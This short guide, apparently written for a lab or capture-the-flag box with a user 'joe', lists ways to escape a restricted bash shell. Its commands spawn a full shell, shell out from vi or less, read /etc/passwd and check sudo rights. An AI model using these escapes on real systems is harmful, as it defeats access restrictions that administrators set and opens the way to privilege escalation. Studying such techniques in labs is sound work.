🔐 What is `rbash`?
`rbash` (restricted bash) disables:
 
- `cd`
 
- Setting `$PATH`
 
- Redirecting output
 
- Running commands with slashes (`/`)
 
- Setting or unsetting env vars


Basically, it wants to cage you in.



---



### 🛠️ Escape Techniques 


Let’s try some of these rbash escape hammers:


#### ✅ 1. Use a Full Path Binary to Spawn a Shell 


Try spawning a normal shell:



```bash
/bin/bash
```


If allowed, you’ll be back in a full shell.



---


✅ 2. Try `env` Bypass


```bash
env -i SHELL=/bin/bash PATH=/bin:/usr/bin /bin/bash
```



---


✅ 3. Use `ssh` to Reconnect as `joe`
If you can SSH into the box as `joe`, you might get a normal shell:


```bash
ssh joe@192.168.146.77
# Use joe's password if you know it
```



---


✅ 4. Use `scp`, `vi`, or `less` Bypass (if allowed)

Try:



```bash
vi
:set shell=/bin/bash
:shell
```


Or:



```bash
less /etc/passwd
# then type !/bin/bash
```

Check what commands you **are**  allowed to run:


```bash
echo $PATH
echo $SHELL
compgen -c  # list all available commands
```



---


✅ 5. Check if `joe` Has `sudo` Privs

This might be the jackpot:



```bash
sudo -l
```

If you can run anything as root or another user, you can escape `rbash` instantly.